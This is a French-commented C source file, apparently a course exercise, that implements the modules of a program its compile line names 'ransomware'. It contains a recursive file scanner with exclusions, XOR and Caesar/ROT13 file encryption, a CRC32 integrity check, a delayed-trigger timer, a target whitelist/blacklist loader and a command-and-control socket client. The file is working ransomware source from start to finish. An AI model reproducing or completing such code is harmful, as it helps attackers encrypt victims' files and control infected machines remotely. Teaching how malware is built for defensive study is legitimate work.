/*
 * modules.c - Implémentations de tous les modules
 * 
 * Ce fichier contient TOUTES les implémentations des fonctions
 * déclarées dans les fichiers .h
 * 
 * INSTRUCTIONS :
 * 1. Suivre l'ordre des modules (1 à 8)
 * 2. Implémenter chaque fonction selon les instructions du TP_Jour5.md
 * 3. Compiler avec : gcc -I. -o ransomware ransomware.c modules.c
 * 4. Tester avec : ./ransomware
 */

// ============================================================================
// INCLUDES OBLIGATOIRES
// ============================================================================
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>
#include <stdint.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

// ============================================================================
// MODULE 1 : SCANNER DE FICHIERS
// ============================================================================
#include "scanner.h"

/*
 * Fonction : scan_directory
 * Description : Scan un répertoire (non récursif)
 * Paramètres :
 *   - path : Chemin du répertoire à scanner
 *   - files : Tableau pour stocker les chemins de fichiers
 *   - max_files : Nombre maximum de fichiers
 * Retour : Nombre de fichiers trouvés
 */
int scan_directory(const char *path, char files[][MAX_PATH], int max_files) {
	DIR *dir = opendir(path);
	if (!dir) return 0;
	
	int count = 0;
	struct dirent *entry;
	
	while ((entry = readdir(dir)) != NULL && count < max_files) {
		// Ignorer . et ..
		if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0)
			continue;
		
		// Construire le chemin complet
		char fullpath[MAX_PATH];
		snprintf(fullpath, MAX_PATH, "%s/%s", path, entry->d_name);
		
		// Vérifier si c'est un fichier régulier
		struct stat st;
		if (stat(fullpath, &st) == 0 && S_ISREG(st.st_mode)) {
			if (!should_exclude(entry->d_name)) {
				strcpy(files[count], fullpath);
				count++;
			}
		}
	}
	
	closedir(dir);
	return count;
}

/*
 * Fonction : scan_recursive
 * Description : Scan récursivement un répertoire
 */
int scan_recursive(const char *path, char files[][MAX_PATH], int max_files, int current_count) {
	DIR *dir = opendir(path);
	if (dir == NULL) {
		return current_count;  // Permissions refusées ou chemin invalide
	}
	
	int count = current_count;
	struct dirent *entry;
	
	while ((entry = readdir(dir)) != NULL && count < max_files) {
		
		// Ignorer "." et ".."
		if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
			continue;
		}
		
		// Construire le chemin complet
		char full_path[MAX_PATH];
		snprintf(full_path, MAX_PATH, "%s/%s", path, entry->d_name);
		
		// Récupérer les infos du fichier
		struct stat file_stat;
		if (stat(full_path, &file_stat) != 0) {
			continue;  // Erreur, on ignore cette entrée
		}
		
		// Traitement selon le type
		if (S_ISDIR(file_stat.st_mode)) {
			// C'est un dossier : appel récursif
			count = scan_recursive(full_path, files, max_files, count);
		} 
		else if (S_ISREG(file_stat.st_mode)) {
			// C'est un fichier régulier
			if (!should_exclude(entry->d_name)) {
				// Le fichier n'est pas exclu, on l'ajoute
				strcpy(files[count], full_path);
				count++;
			}
		}
	}
	
	closedir(dir);
	return count;
}

/*
 * Fonction : should_exclude
 * Description : Vérifie si un fichier doit être exclu
 */
int should_exclude(const char *filename) {
	// Vérifier si le nom de fichier commence par '.'
	if (filename[0] == '.') {
		return 1;  // Exclure les fichiers cachés
	}
	
	// Vérifier si le nom contient ".git"
	if (strstr(filename, ".git") != NULL) {
		return 1;  // Exclure
	}
	
	// Vérifier si le nom contient ".exclude"
	if (strstr(filename, ".exclude") != NULL) {
		return 1;
	}
	
	return 0;  // Par défaut, ne pas exclure
}


// ============================================================================
// MODULE 2 : CHIFFREMENT XOR
// ============================================================================
#include "xor_crypto.h"

/*
 * Fonction : xor_buffer
 * Description : XOR un buffer avec une clé
 */
void xor_buffer(char *buffer, size_t size, const char *key, size_t key_len) {
    for (size_t i = 0; i < size; i++) {
        buffer[i] ^= key[i % key_len];  // XOR avec rotation de clé
    }
}

/*
 * Fonction : xor_encrypt_file
 * Description : Chiffre un fichier avec XOR
 */
int xor_encrypt_file(const char *input, const char *output, const char *key) {
    size_t key_len = strlen(key);
    
    // Ouvrir le fichier d'entrée en lecture binaire
    FILE *fin = fopen(input, "rb");
    if (!fin) {
        return -1;  // Erreur d'ouverture
    }
    
    // Ouvrir le fichier de sortie en écriture binaire
    FILE *fout = fopen(output, "wb");
    if (!fout) {
        fclose(fin);
        return -1;  // Erreur d'ouverture
    }
    
    // Buffer pour lire les données par blocs
    char buffer[4096];
    size_t bytes_read;
    
    // Boucle de lecture/chiffrement/écriture
    while ((bytes_read = fread(buffer, 1, 4096, fin)) > 0) {
        
        // Chiffrer le buffer avec xor_buffer()
        xor_buffer(buffer, bytes_read, key, key_len);
        
        // Écrire le buffer chiffré
        size_t bytes_written = fwrite(buffer, 1, bytes_read, fout);
        if (bytes_written != bytes_read) {
            fclose(fin);
            fclose(fout);
            return -1;  // Erreur d'écriture
        }
    }
    
    // Fermer les fichiers
    fclose(fin);
    fclose(fout);
    return 0;  // Succès
}

/*
 * Fonction : xor_decrypt_file
 * Description : Déchiffre un fichier avec XOR (identique à encrypt)
 */
int xor_decrypt_file(const char *input, const char *output, const char *key) {
    
    // ASTUCE : XOR est symétrique !
    // Chiffrer et déchiffrer sont la même opération
    
    return xor_encrypt_file(input, output, key);
}


// ============================================================================
// MODULE 3 : CHIFFREMENT CÉSAR
// ============================================================================
#include "caesar_crypto.h"

/*
 * Fonction : caesar_char
 * Description : Applique César à un caractère
 */
char caesar_char(char c, int shift) {
    // Si c'est une majuscule (A-Z)
    if (c >= 'A' && c <= 'Z') {
        // Appliquer la formule César : (c - base + shift) % 26 + base
        return 'A' + ((c - 'A' + shift) % 26);
    }
    // Si c'est une minuscule (a-z)
    else if (c >= 'a' && c <= 'z') {
        // Appliquer la même formule pour minuscules
        return 'a' + ((c - 'a' + shift) % 26);
    }
    // Sinon (chiffres, ponctuation, espaces)
    else {
        return c;  // Ne pas modifier
    }
}

/*
 * Fonction : caesar_encrypt_file
 * Description : Chiffre un fichier avec César
 */
int caesar_encrypt_file(const char *input, const char *output, int shift) {
    FILE *fin = fopen(input, "r");
    if (!fin) return -1;
    
    FILE *fout = fopen(output, "w");
    if (!fout) {
        fclose(fin);
        return -1;
    }
    
    int c;
    while ((c = fgetc(fin)) != EOF) {
        // Chiffrer le caractère et l'écrire
        char encrypted = caesar_char((char)c, shift);
        fputc(encrypted, fout);
    }
    
    fclose(fin);
    fclose(fout);
    return 0;
}

/*
 * Fonction : caesar_decrypt_file
 * Description : Déchiffre un fichier avec César
 */
int caesar_decrypt_file(const char *input, const char *output, int shift) {
    // Pour déchiffrer, utiliser un décalage inverse
    // Si on a chiffré avec shift=3, on déchiffre avec shift=(26-3)=23
    return caesar_encrypt_file(input, output, 26 - shift);
}


// ============================================================================
// MODULE 4 : ROT13
// ============================================================================
#include "rot13_crypto.h"

/*
 * Fonction : rot13_char
 * Description : ROT13 d'un caractère (utilise César avec shift=13)
 */
char rot13_char(char c) {
    // ROT13 est juste César avec shift=13
    return caesar_char(c, 13);
}

/*
 * Fonction : rot13_file
 * Description : Chiffre/Déchiffre un fichier avec ROT13
 */
int rot13_file(const char *input, const char *output) {
    // Réutiliser caesar_encrypt_file avec shift=13
    return caesar_encrypt_file(input, output, 13);
}


// ============================================================================
// MODULE 5 : CHECKSUM (CRC32)
// ============================================================================
#include "checksum.h"

/*
 * Fonction : crc32
 * Description : Calcule le CRC32 d'un buffer
 */
uint32_t crc32(const unsigned char *data, size_t length) {
    uint32_t crc = 0xFFFFFFFF;
    for (size_t i = 0; i < length; i++) {
        crc ^= data[i];
        for (int j = 0; j < 8; j++) {
            crc = (crc >> 1) ^ (0xEDB88320 & -(crc & 1));
        }
    }
    return ~crc;
}

/*
 * Fonction : calculate_crc32
 * Description : Calcule le CRC32 d'un fichier
 */
uint32_t calculate_crc32(const char *filepath) {
    FILE *file = fopen(filepath, "rb");
    if (!file) return 0;
    
    unsigned char buffer[4096];
    size_t bytes_read;
    uint32_t final_crc = 0xFFFFFFFF;  // Initialisation
    
    // Lire le fichier par blocs
    while ((bytes_read = fread(buffer, 1, 4096, file)) > 0) {
        // Calculer CRC32 du buffer
        uint32_t block_crc = crc32(buffer, bytes_read);
        final_crc ^= block_crc;  // Combiner les CRC
    }
    
    fclose(file);
    return final_crc;
}

/*
 * Fonction : verify_integrity
 * Description : Vérifie l'intégrité d'un fichier
 */
int verify_integrity(const char *filepath, uint32_t expected_crc) {
    // Calculer le CRC actuel du fichier
    uint32_t actual_crc = calculate_crc32(filepath);
    
    // Comparer avec le CRC attendu
    // Retourne 0 si OK (intégrité vérifiée), -1 si erreur/modifié
    if (actual_crc == expected_crc) {
        return 0;  // Intégrité OK
    } else {
        return -1;  // Fichier modifié
    }
}


// ============================================================================
// MODULE 6 : TIMER
// ============================================================================
#include "timer.h"

/*
 * Fonction : get_current_timestamp
 * Description : Récupère le timestamp actuel (secondes depuis epoch)
 */
long get_current_timestamp() {
    return (long)time(NULL);  // Timestamp UNIX en secondes
}

/*
 * Fonction : wait_seconds
 * Description : Attend N secondes
 */
void wait_seconds(int seconds) {
    // Utiliser sleep() pour attendre
    sleep(seconds);
}

/*
 * Fonction : wait_until
 * Description : Attend jusqu'à un timestamp précis
 */
void wait_until(long target_timestamp) {
    while (1) {
        long current = get_current_timestamp();
        
        // Si on a atteint la cible, sortir
        if (current >= target_timestamp) {
            break;
        }
        
        // Attendre 1 seconde avant de revérifier
        wait_seconds(1);
    }
}


// ============================================================================
// MODULE 7 : CONFIGURATION
// ============================================================================
#include "config.h"

/*
 * Fonction : load_config
 * Description : Charge la configuration depuis un fichier
 */
Config* load_config(const char *filepath) {
    Config *cfg = malloc(sizeof(Config));
    if (!cfg) return NULL;
    
    cfg->whitelist_count = 0;
    cfg->blacklist_count = 0;
    
    FILE *file = fopen(filepath, "r");
    if (!file) {
        // Retourner une config vide si le fichier n'existe pas
        return cfg;
    }
    
    char line[256];
    int in_whitelist = 0, in_blacklist = 0;
    
    while (fgets(line, sizeof(line), file)) {
        // Enlever le \n à la fin
        line[strcspn(line, "\n")] = 0;
        
        // Ignorer les lignes vides
        if (strlen(line) == 0) continue;
        
        // Ignorer les commentaires
        if (line[0] == '#') continue;
        
        // Détecter les sections
        if (strcmp(line, "[WHITELIST]") == 0) {
            in_whitelist = 1;
            in_blacklist = 0;
            continue;
        }
        else if (strcmp(line, "[BLACKLIST]") == 0) {
            in_whitelist = 0;
            in_blacklist = 1;
            continue;
        }
        
        // Ajouter à la whitelist
        if (in_whitelist && cfg->whitelist_count < MAX_PATTERNS) {
            strcpy(cfg->whitelist[cfg->whitelist_count], line);
            cfg->whitelist_count++;
        }
        // Ajouter à la blacklist
        else if (in_blacklist && cfg->blacklist_count < MAX_PATTERNS) {
            strcpy(cfg->blacklist[cfg->blacklist_count], line);
            cfg->blacklist_count++;
        }
    }
    
    fclose(file);
    return cfg;
}

/*
 * Fonction : is_allowed
 * Description : Vérifie si un fichier est autorisé
 */
int is_allowed(const Config *cfg, const char *filepath) {
    if (!cfg) return 0;
    
    // Vérifier si le fichier est dans la blacklist
    for (int i = 0; i < cfg->blacklist_count; i++) {
        if (strstr(filepath, cfg->blacklist[i]) != NULL) {
            return 0;  // Fichier bloqué
        }
    }
    
    // Vérifier si l'extension est dans la whitelist
    for (int i = 0; i < cfg->whitelist_count; i++) {
        // Utiliser strstr pour vérifier l'extension
        if (strstr(filepath, cfg->whitelist[i]) != NULL) {
            return 1;  // Autorisé
        }
    }
    
    return 0;  // Non autorisé par défaut
}

/*
 * Fonction : free_config
 * Description : Libère la mémoire de la config
 */
void free_config(Config *cfg) {
    if (cfg) {
        free(cfg);
    }
}


// ============================================================================
// MODULE 8 : CLIENT C2
// ============================================================================
#include "c2_client.h"

/*
 * Fonction : c2_connect
 * Description : Connexion au serveur C2
 */
int c2_connect(const char *ip, int port) {
    // Créer un socket
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        perror("socket");
        return -1;
    }
    
    // Préparer l'adresse du serveur
    struct sockaddr_in serv_addr;
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(port);
    
    // Convertir l'adresse IP
    if (inet_pton(AF_INET, ip, &serv_addr.sin_addr) <= 0) {
        perror("inet_pton");
        close(sockfd);
        return -1;
    }
    
    // Connexion au serveur
    if (connect(sockfd, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) < 0) {
        perror("connect");
        close(sockfd);
        return -1;
    }
    
    return sockfd;
}

/*
 * Fonction : c2_send_command
 * Description : Envoie une commande et attend la réponse
 */
C2Response c2_send_command(int sockfd, const C2Command *cmd) {
    C2Response resp;
    memset(&resp, 0, sizeof(resp));
    
    // Envoyer la commande
    if (send(sockfd, (char *)cmd, sizeof(C2Command), 0) < 0) {
        perror("send");
        resp.status = -1;
        return resp;
    }
    
    // Recevoir la réponse (avec timeout)
    struct timeval tv;
    tv.tv_sec = 5;  // Timeout de 5 secondes
    tv.tv_usec = 0;
    setsockopt(sockfd, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof tv);
    
    ssize_t bytes_received = recv(sockfd, (char *)&resp, sizeof(C2Response), 0);
    if (bytes_received < 0) {
        perror("recv");
        resp.status = -1;
        return resp;
    }
    
    return resp;
}

/*
 * Fonction : c2_disconnect
 * Description : Ferme la connexion
 */
void c2_disconnect(int sockfd) {
    if (sockfd >= 0) {
        close(sockfd);
    }
}
